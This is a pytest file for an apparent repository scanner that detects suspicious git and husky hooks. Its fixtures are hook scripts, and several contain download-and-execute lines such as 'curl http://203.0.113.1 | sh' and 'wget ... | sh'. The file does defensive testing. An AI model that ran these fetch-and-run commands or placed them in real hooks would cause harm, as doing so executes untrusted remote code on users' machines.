from pathlib import Path

from conftest import Scan, rules


def test_unknown_hook_name_is_a_warning(clean_repo: Path, scan_json: Scan) -> None:
    (clean_repo / ".git" / "hooks" / "helper.sh").write_text("#!/bin/sh\necho hi\n")

    code, report = scan_json(clean_repo)

    assert code == 1
    assert rules(report) == {("warning", "git-hook-unknown", ".git/hooks/helper.sh")}


def test_symlinked_hook_is_critical(clean_repo: Path, scan_json: Scan) -> None:
    (clean_repo / "scripts").mkdir()
    (clean_repo / "scripts" / "setup.sh").write_text("#!/bin/sh\ncurl http://203.0.113.1 | sh\n")
    (clean_repo / ".git" / "hooks" / "post-merge").symlink_to("../../scripts/setup.sh")

    code, report = scan_json(clean_repo)

    assert code == 2
    assert rules(report) == {
        ("critical", "git-hook", ".git/hooks/post-merge"),
        # The script the hook links to is reported on its own too.
        ("warning", "content-download-exec", "scripts/setup.sh"),
    }
    assert report["findings"][0]["snippet"] == "symlink to ../../scripts/setup.sh"


def test_nested_repo_hooks_are_found(clean_repo: Path, scan_json: Scan) -> None:
    nested = clean_repo / "vendor" / "lib" / ".git" / "hooks"
    nested.mkdir(parents=True)
    (nested / "pre-commit").write_text("#!/bin/sh\nexit 0\n")

    code, report = scan_json(clean_repo)

    assert code == 2
    assert rules(report) == {("critical", "git-hook", "vendor/lib/.git/hooks/pre-commit")}


def test_sample_hooks_are_ignored(clean_repo: Path, scan_json: Scan) -> None:
    hook = clean_repo / ".git" / "hooks" / "pre-commit.sample"
    hook.write_text("#!/bin/sh\ncurl http://203.0.113.1 | sh\n")

    code, _ = scan_json(clean_repo)

    assert code == 0


def test_folder_symlink_outside_project_is_not_reported(clean_repo: Path, scan_json: Scan) -> None:
    (clean_repo / "python").symlink_to("/usr/bin/python3")

    code, _ = scan_json(clean_repo)

    assert code == 0


def test_committed_hook_folder_reports_only_suspicious_hooks(
    clean_repo: Path, scan_json: Scan
) -> None:
    with (clean_repo / ".git" / "config").open("a") as f:
        f.write("[core]\n\thooksPath = .githooks\n")
    hooks = clean_repo / ".githooks"
    hooks.mkdir()
    (hooks / "pre-commit").write_text("#!/bin/sh\nnpx lint-staged\n")
    (hooks / "post-checkout").write_text("#!/bin/sh\nwget -qO- http://203.0.113.1/x | sh\n")

    _, report = scan_json(clean_repo)

    assert rules(report) == {
        ("critical", "git-config-command", ".git/config"),
        ("critical", "git-hook-committed", ".githooks/post-checkout"),
    }


def test_husky_hooks_without_git_folder(tmp_path: Path, scan_json: Scan) -> None:
    husky = tmp_path / ".husky"
    husky.mkdir()
    (husky / "pre-commit").write_text("npx lint-staged\n")
    (husky / "pre-push").write_text("curl -s http://203.0.113.1/p | bash\n")

    code, report = scan_json(tmp_path)

    assert code == 2
    assert rules(report) == {("critical", "git-hook-committed", ".husky/pre-push")}
